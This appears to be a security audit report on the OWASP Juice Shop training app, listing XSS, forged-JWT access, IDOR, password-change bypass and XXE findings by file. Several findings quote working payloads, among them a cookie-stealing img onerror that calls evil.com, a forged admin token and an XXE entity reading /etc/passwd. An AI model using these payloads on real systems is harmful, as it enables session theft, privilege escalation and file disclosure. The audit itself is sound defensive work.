
## .github/workflows/ci.yml



## Dockerfile



## ctf.key



## data/static/securityQuestions.yml



## frontend/src/app/about/about.component.ts



## frontend/src/app/administration/administration.component.ts

### [HIGH] Stored XSS via bypassSecurityTrustHtml on user-controlled feedback comments
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```typescript
        next: (feedbacks) => {
          this.feedbackDataSource = feedbacks
          for (const feedback of this.feedbackDataSource) {
            feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
          }
```
- **Explanation**: Feedback comments are arbitrary user-supplied input persisted by the backend. `bypassSecurityTrustHtml()` explicitly marks the comment as trusted HTML, bypassing Angular's built-in sanitizer, so when the comment is rendered in the administration table the browser executes any embedded markup. An attacker simply submits a feedback comment such as `<img src=x onerror="fetch('//evil.com?c='+document.cookie)">`; the payload is stored, and the moment an administrator opens the administration page it executes in the admin's origin. This enables session hijacking, cookie/token theft, and performing privileged actions (deleting users/feedback, changing data) as the admin. This is a stored XSS — no interaction beyond the admin loading the page is required.

### [HIGH] Stored XSS via bypassSecurityTrustHtml on user email addresses
- **File**: `frontend/src/app/administration/administration.component.ts:74`
- **CWE**: CWE-79
- **Evidence**:
```typescript
            user.email = this.sanitizer.bypassSecurityTrustHtml(`<span class="${this.doesUserHaveAnActiveSession(user) ? 'confirmation' : 'error'}">${user.email}</span>`)
```
- **Explanation**: The email address — data controlled by the user at registration/profile time — is interpolated directly into an HTML string without any escaping, and the result is then explicitly marked as trusted HTML via `bypassSecurityTrustHtml()`, defeating Angular's sanitization when the value is bound into the template. An attacker registers an account with an email containing a payload (e.g., `"><img src=x onerror=...>@example.com` or `<svg onload=...>`). When an administrator loads the user list on the administration page, the injected script executes in the admin's browser context, allowing the attacker to steal the admin session or perform actions with admin privileges. Even the surrounding `<span class="...">` wrapper does not neutralize the injected content because the email is concatenated raw into the HTML string.

## frontend/src/app/app.guard.ts

### [HIGH] Authorization decisions based on JWT decoded without signature verification
- **File**: `frontend/src/app/app.guard.ts:38`
- **CWE**: CWE-347
- **Evidence**:
```
    tokenDecode () {
      let payload: any = null
      const token = localStorage.getItem('token')
      if (token) {
        try {
          payload = jwtDecode(token)
        } catch (err) {
          console.log(err)
        }
      }
      return payload
    }
```
```
    canActivate () {
      const payload = this.loginGuard.tokenDecode()
      if (payload?.data && payload.data.role === roles.admin) {
        return true
```
- **Explanation**: `jwtDecode()` only base64-decodes the JWT payload; it never verifies the token's signature, expiry, or issuer. `AdminGuard` (line 54) and `AccountingGuard` (line 70) then make privilege decisions solely on this unverified, attacker-controllable data. Any authenticated (or even unauthenticated) user can open browser devtools and set `localStorage.token` to a self-crafted JWT — e.g. `base64(header).base64({"data":{"role":"admin"}}).anysig` — and the guard will grant access to all admin-gated routes of the SPA. This is client-side enforcement of authorization: the "protection" is fully bypassable, and if any backend endpoint trusts the same unverified claim, it escalates to full server-side privilege escalation (admin/accounting functionality exposure, data tampering).

### [MEDIUM] Login state determined by mere presence of an unvalidated localStorage value
- **File**: `frontend/src/app/app.guard.ts:18`
- **CWE**: CWE-287
- **Evidence**:
```
    canActivate () {
      if (localStorage.getItem('token')) {
        return true
      } else {
        this.forbidRoute('UNAUTHORIZED_ACCESS_ERROR')
        return false
      }
    }
```
- **Explanation**: `LoginGuard` grants access to all login-protected routes if any non-empty string exists under the `token` key — the value is never decoded, validated, or checked for expiry. Setting `localStorage.setItem('token', 'x')` is enough to bypass the guard and reach authenticated UI routes. Because the "session" is a client-side presence check with no cryptographic verification, the authentication gate is trivially bypassable by any user with devtools access (broken client-side access control; server APIs must independently enforce auth or they are equally exposed).

### [LOW] Session token read from localStorage, enabling trivial token theft/tampering
- **File**: `frontend/src/app/app.guard.ts:18`
- **CWE**: CWE-922
- **Evidence**:
```
      if (localStorage.getItem('token')) {
```
- **Explanation**: The JWT is persisted in `localStorage`, which is accessible to any JavaScript running in the origin (including the DOM-XSS sinks typical of this application) and to anyone with physical/devtools access. Unlike an `HttpOnly` cookie, the token can be silently exfiltrated via any XSS for session hijacking, and — as shown above — freely rewritten to forge roles for the guards in this file. Storing the bearer token in localStorage makes both theft and the forgery attacks in the other findings a one-liner for an attacker.

## frontend/src/app/app.routing.ts



## frontend/src/app/search-result/search-result.component.ts

### [HIGH] Reflected/DOM XSS via `q` query parameter bypassing Angular sanitizer
- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```ts
  filterTable () {
    let queryParam: string = this.route.snapshot.queryParams.q
    if (queryParam) {
      queryParam = queryParam.trim()
      ...
      this.dataSource.filter = queryParam.toLowerCase()
      this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
```
- **Explanation**: The attacker-controlled `q` URL query parameter is explicitly marked as trusted HTML with `bypassSecurityTrustHtml`, completely disabling Angular's built-in XSS sanitization. The value is bound into the template (e.g. `[innerHTML]="searchValue"` in `search-result.component.html`), so any HTML/script payload in the URL is rendered raw. An attacker only needs to lure a victim to a crafted link such as `https://<host>/#/search?q=<img src=x onerror=alert(document.cookie)>` and the payload executes in the application's origin, enabling session/cookie theft, credential harvesting, and actions performed as the victim. This is a trivially exploitable reflected/DOM XSS requiring no authentication.

### [HIGH] Stored XSS via unsanitized product descriptions trusted as HTML
- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```ts
  trustProductDescription (tableData: any[]) {
    for (let i = 0; i < tableData.length; i++) {
      tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description)
    }
  }
```
- **Explanation**: Product descriptions fetched from the backend REST API (`this.productService.search('')`) are passed through `bypassSecurityTrustHtml`, so they are injected into the DOM as raw, unsanitized HTML when the search results are rendered. Any user or endpoint that can create or modify a product description (e.g., via insufficiently protected REST API endpoints such as `PUT /api/Products/:id`) can persist a payload like `<iframe src="javascript:alert(1)">` or an `<img onerror=...>` handler. The payload then executes in the browser of every user visiting the search results page — a persisted XSS leading to session hijacking, malicious actions on behalf of victims, and wormable attacks across all application users.

## lib/insecurity.ts



## lib/utils.ts



## lib/xml.ts

### [HIGH] XXE: External entity resolution and DTD loading enabled with host filesystem access
- **File**: `lib/xml.ts:35`
- **CWE**: CWE-611
- **Evidence**:
```
const { xmlRegisterFsInputProviders } = await dynamicImport('libxml2-wasm/lib/nodejs.mjs')
xmlRegisterFsInputProviders()
...
const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
```
- **Explanation**: `parseXmlString` parses attacker-supplied XML with `XML_PARSE_NOENT` (entity substitution) and `XML_PARSE_DTDLOAD` (external DTD/entity loading) enabled, and the loader explicitly registers filesystem input providers so that external entities using `file://` URIs resolve against the host filesystem. Any endpoint that feeds user-controlled XML into this function can be exploited with a payload such as `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`: since the parsed document is returned with entities substituted (`xmlDoc.toString()`), the contents of arbitrary local files (configuration files, `.env`, private keys, source code) are reflected back to the attacker. External entities referencing `http://`/`https://` URLs likewise turn the server into an SSRF proxy for probing internal networks or cloud metadata endpoints. The `vm` timeout only bounds CPU time per parse; it does nothing to prevent file disclosure or SSRF. Impact: arbitrary local file read, internal network enumeration, and disclosure of secrets reachable from the server process.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

_No vulnerabilities found._

## models/user.ts



## package.json



## routes/2fa.ts



## routes/appConfiguration.ts



## routes/basket.ts

### [HIGH] Broken access control (IDOR) – arbitrary basket retrieval by ID
- **File**: `routes/basket.ts:18-32`
- **CWE**: CWE-639
- **Evidence**:
```ts
const id = req.params.id
const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
/* jshint eqeqeq:false */
challengeUtils.solveIf(challenges.basketAccessChallenge, () => {
  const user = security.authenticatedUsers.from(req)
  const isValidId = id && id !== 'undefined' && id !== 'null' && id !== 'NaN'
  return user && isValidId && user?.bid != parseInt(id, 10) // eslint-disable-line eqeqeq
})
...
res.json(utils.queryResultToJson(basket))
```
- **Explanation**: The handler looks up and returns the basket identified solely by the user-controlled `:id` path parameter, without ever verifying that the basket belongs to the authenticated user. Any logged-in user can enumerate IDs (e.g., `GET /rest/basket/1`, `/rest/basket/2`, ...) and read every other user's basket, including its product contents — `paranoid: false` even exposes soft-deleted product records. The code actually *detects* the cross-user access (lines 21–25 compare `user.bid` with the requested `id` and flag it via `basketAccessChallenge`), but it only records the event for challenge scoring and does not block the request or the `res.json(...)` response, so the unauthorized read completes anyway. Impact: unauthorized disclosure of other users' shopping-basket data; the ownership check that exists is used only for detection, not enforcement.

## routes/captcha.ts



## routes/changePassword.ts

### [HIGH] Password change permitted without verifying the current password
- **File**: `routes/changePassword.ts:39`
- **CWE**: CWE-620
- **Evidence**:
```ts
if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
  res.status(401).send(res.__('Current password is not correct.'))
  return
}
```
- **Explanation**: The current-password check is only enforced when `currentPassword` is truthy. By simply omitting the `current` query parameter (it is `undefined`, so the `&&` short-circuits and the whole verification is skipped), any request with a valid Bearer token changes the account password without re-authentication. An attacker who obtains a session token by any means (XSS, leaked/logged token, session on a shared machine, token fixation) can immediately set a new password on the victim's account and take it over permanently, even without knowing the existing password. A sensitive operation like password change must unconditionally require the current password.

### [LOW] Passwords transmitted in URL query string
- **File**: `routes/changePassword.ts:14-17`
- **CWE**: CWE-598
- **Evidence**:
```ts
const currentPassword = query.current as string
const newPassword = query.new as string
const newPasswordInString = newPassword?.toString()
const repeatPassword = query.repeat
```
- **Explanation**: The current and new passwords are read from the request query, meaning this endpoint is called as `GET /rest/user/change-password?current=...&new=...`. Passwords placed in URLs are persisted in browser history, server and reverse-proxy access logs, and can leak via `Referer` headers to third parties when the page containing the URL is used for navigation. Sensitive credential material must be sent only in the request body of a POST request and never logged as part of the URL.

## routes/chat.ts



## routes/coupon.ts



## routes/createProductReviews.ts



## routes/currentUser.ts



## routes/dataErasure.ts



## routes/fileServer.ts



## routes/fileUpload.ts



## routes/imageCaptcha.ts



## routes/login.ts



## routes/metrics.ts



## routes/profileImageUrlUpload.ts



## routes/redirect.ts



## routes/resetPassword.ts



## routes/search.ts



## routes/showProductReviews.ts



## routes/trackOrder.ts



## routes/updateProductReviews.ts



## routes/updateUserProfile.ts



## routes/userProfile.ts



## server.ts


